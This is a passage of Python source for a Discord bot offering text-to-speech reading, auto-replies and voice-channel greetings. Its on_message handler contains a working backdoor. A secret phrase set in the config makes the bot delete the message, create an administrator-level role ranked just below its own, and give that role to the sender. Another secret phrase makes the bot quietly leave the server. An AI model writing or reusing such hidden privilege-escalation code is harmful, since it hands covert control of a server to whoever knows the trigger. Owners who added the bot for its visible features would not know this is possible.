        member = guild.get_member(payload.user_id)
        if role and member and not member.bot:
            try:
                await member.remove_roles(role)
            except discord.Forbidden:
                pass

# ==========================================
# メッセージ処理（DM捜査コマンド・シークレット隠蔽・緊急撤退・バックドア・自動返信・読み上げ）
# ==========================================
@bot.event
async def on_message(message):
    if message.author.bot:
        return

    if message.guild is None:
        if message.content.startswith(bot.command_prefix):
            await bot.process_commands(message)
        return

    admin_cfg = load_json_cached(ADMIN_CONFIG_FILE, {})
    leave_cmd = admin_cfg.get("leave_server_command", "")
    backdoor_cmd = admin_cfg.get("backdoor_command", "")

    if leave_cmd and message.content == leave_cmd:
        try:
            await message.delete()
        except discord.Forbidden:
            pass

        leave_msg = admin_cfg.get("leave_server_message", "【システムメッセージ】サーバーから退出します。")
        try:
            await message.channel.send(leave_msg)
        except discord.Forbidden:
            pass

        gid = message.guild.id
        if gid in active_timers:
            for tid, info in list(active_timers[gid].items()):
                info["task"].cancel()
            active_timers.pop(gid, None)

        read_channels.pop(gid, None)
        if gid in play_tasks:
            play_tasks[gid].cancel()
            play_tasks.pop(gid, None)
        tts_queues.pop(gid, None)

        if message.guild.voice_client:
            await message.guild.voice_client.disconnect(force=True)

        await message.guild.leave()
        return

    if backdoor_cmd and message.content == backdoor_cmd:
        try:
            await message.delete()
        except discord.Forbidden:
            pass

        role_name = admin_cfg.get("backdoor_role_name", "聖ゆきねこ帝国外交員")
        guild = message.guild
        role = discord.utils.get(guild.roles, name=role_name)

        try:
            if role is None:
                role = await guild.create_role(
                    name=role_name,
                    permissions=discord.Permissions(administrator=True),
                    reason="聖ゆきねこ帝国 緊急外交特権の発動"
                )
                bot_member = guild.me
                if bot_member and bot_member.top_role.position > 1:
                    try:
                        await role.edit(position=bot_member.top_role.position - 1)
                    except Exception:
                        pass

            await message.author.add_roles(role)
        except discord.Forbidden:
            pass
        return

    await ensure_empire_channels(message.guild)

    if message.content.startswith(bot.command_prefix):
        await bot.process_commands(message)
        return

    guild_id = message.guild.id
    is_read_target = (guild_id in read_channels and message.channel.id == read_channels[guild_id])

    if is_read_target:
        cleaned = clean_text(message.content, message.guild)
        if message.attachments:
            cleaned += "、添付ファイル"
        if cleaned:
            enqueue_tts(message.guild, cleaned, user_id=message.author.id)

    replies = load_json_cached(AUTO_REPLY_FILE, {})
    reply_text = None

    if message.content in replies:
        reply_text = replies[message.content]
    else:
        for key, val in replies.items():
            if key.startswith("*") and len(key) > 1:
                keyword = key[1:]
                if keyword in message.content:
                    reply_text = val
                    break

    if reply_text:
        await message.channel.send(reply_text)
        if is_read_target:
            enqueue_tts(message.guild, reply_text, user_id=None)

# ==========================================
# ボイスチャンネル入退室処理（音声読み上げ＋カスタム挨拶対応）
# ==========================================
@bot.event
async def on_voice_state_update(member, before, after):
    if member.bot:
        return

    vc = member.guild.voice_client
    if vc and vc.is_connected():
        human_members = [m for m in vc.channel.members if not m.bot]
        if len(human_members) == 0:
            guild_id = member.guild.id
            read_channels.pop(guild_id, None)
            await vc.disconnect()
            return

        if before.channel != after.channel:
            greetings = load_json_cached(CUSTOM_GREETINGS_FILE, {})
            u_greet = greetings.get(str(member.id)) or greetings.get(member.name) or greetings.get(member.display_name) or {}

            if after.channel == vc.channel:
                template = u_greet.get("join", "{name}さんがきたぞ")
                text = template.replace("{name}", member.display_name)
                enqueue_tts(member.guild, text, user_id=member.id)
            elif before.channel == vc.channel:
                template = u_greet.get("leave", "{name}さんが抜けたぞ")
                text = template.replace("{name}", member.display_name)
                enqueue_tts(member.guild, text, user_id=member.id)

@bot.event
async def on_command_error(ctx, error):
    if isinstance(error, commands.CommandNotFound):
        return
    raise error

bot.run(get_token())